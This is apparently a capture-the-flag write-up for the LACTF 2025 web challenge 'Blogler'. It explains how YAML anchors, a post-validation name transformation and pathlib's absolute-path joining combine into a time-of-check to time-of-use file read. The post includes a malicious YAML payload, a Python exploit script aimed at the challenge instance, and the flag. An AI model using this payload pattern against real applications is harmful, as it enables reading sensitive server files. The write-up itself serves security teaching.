# Blogler Writeup - LACTF 2025

**Category:** Web
**Flag:** `lactf{7m_g0nn4_bl0g_y0u}`

## TL;DR

YAML anchors let us create two references to the same object. The app validates a "safe" filename, then accidentally overwrites it with a dangerous one through a shared reference. Classic case of "check then use" going wrong.

## The Challenge

We're given a Flask blogging app where users can:
- Register/login
- Upload blog posts (markdown files)
- Edit their config via YAML

The flag is at `/flag` on the server. Our goal is to read it.

## Code Analysis

Looking at `app.py`, there's a config update feature that parses user-supplied YAML:

```python
def validate_conf(old_cfg: dict, uploaded_conf: str) -> dict | str:
    conf = yaml.safe_load(uploaded_conf)

    # validate all blog entries
    for i, blog in enumerate(conf["blogs"]):
        file_name = blog["name"]
        file_path = (blog_path / file_name).resolve()

        # LFI protection
        if "../" in file_name or file_name.startswith("/") or not file_path.is_relative_to(blog_path):
            return "hacking attempt detected"

    # After validation, update user display name
    conf["user"]["name"] = display_name(conf["user"].get("name", old_cfg["user"]["name"]))
    return conf
```

The LFI protection looks solid:
1. No `../` allowed
2. Can't start with `/`
3. Resolved path must stay inside `blog_path`

But there's something sneaky happening with `display_name()`:

```python
def display_name(username: str) -> str:
    return "".join(p.capitalize() for p in username.split("_"))
```

This function splits by underscore, capitalizes each part, and joins them back together.

## The Bugs

### Bug 1: YAML Anchors Create Shared Objects

YAML has a feature called "anchors" that lets you reference the same object multiple times:

```yaml
blogs:
  - &shared
    title: "My Blog"
    name: "safe.md"
user: *shared
```

Here, `user` and `blogs[0]` are literally the **same Python dict object**. If you modify one, you modify both:

```python
>>> data['user']['name'] = 'EVIL'
>>> print(data['blogs'][0]['name'])
'EVIL'
```

### Bug 2: display_name() Can Create Absolute Paths

Check this out:

```python
>>> display_name("_/flag")
'/flag'
```

The underscore gets split off, leaving `/flag` which stays unchanged after `capitalize()`.

### Bug 3: pathlib Replaces Base Path with Absolute Paths

In Python's pathlib, if you join with an absolute path, it replaces the entire thing:

```python
>>> Path('/app/blogs') / '/flag'
Path('/flag')
```

## Putting It Together

Here's the attack:

1. **Submit this YAML config:**
```yaml
blogs:
  - &shared
    title: "Flag"
    name: "_/flag"
user: *shared
```

2. **Validation happens:**
   - `blogs[0]["name"]` is `"_/flag"`
   - No `../` in it? ✓
   - Doesn't start with `/`? ✓
   - Resolves to `/app/blogs/_/flag` which is inside `blog_path`? ✓
   - All checks pass!

3. **Then the sneaky part runs:**
```python
conf["user"]["name"] = display_name(conf["user"].get("name", ...))
```
   - `conf["user"].get("name")` returns `"_/flag"` (remember, user === blogs[0])
   - `display_name("_/flag")` returns `"/flag"`
   - This gets assigned to `conf["user"]["name"]`
   - But wait... `user` and `blogs[0]` are the same object!
   - So `blogs[0]["name"]` is now `"/flag"` too!

4. **When we view the blog:**
```python
(blog_path / blog["name"]).read_text()
# becomes: Path('/app/blogs') / '/flag'
# which is: Path('/flag')
```

We just read `/flag`!

## Exploit Script

```python
import requests

s = requests.Session()
url = "https://blogler-xeq26.instancer.lac.tf"

# Register
s.post(f"{url}/register", data={"username": "hacker", "password": "pass"})

# Upload malicious config
payload = """
blogs:
  - &shared
    title: "Flag"
    name: "_/flag"
user: *shared
"""
s.post(f"{url}/config", data={"config": payload})

# Read the flag
r = s.get(f"{url}/blog/hacker")
print(r.text)
```

## Why This Works

The fundamental issue is a **Time-of-Check to Time-of-Use (TOCTOU)** bug combined with **shared mutable state**:

1. The filename is validated while it's safe (`_/flag`)
2. A transformation happens that makes it dangerous (`/flag`)
3. The dangerous version is used later for file access

The YAML anchor trick is what makes this possible - without shared object references, modifying `user["name"]` wouldn't affect `blogs[0]["name"]`.

## Lessons Learned

- Be careful with YAML anchors - they create shared mutable objects
- Validate data as close to the point of use as possible
- Watch out for transformations that happen after validation
- pathlib's behavior with absolute paths can be surprising

## Flag

```
lactf{7m_g0nn4_bl0g_y0u}
```

("I'm gonna blog you" - cute pun on the attack vector!)
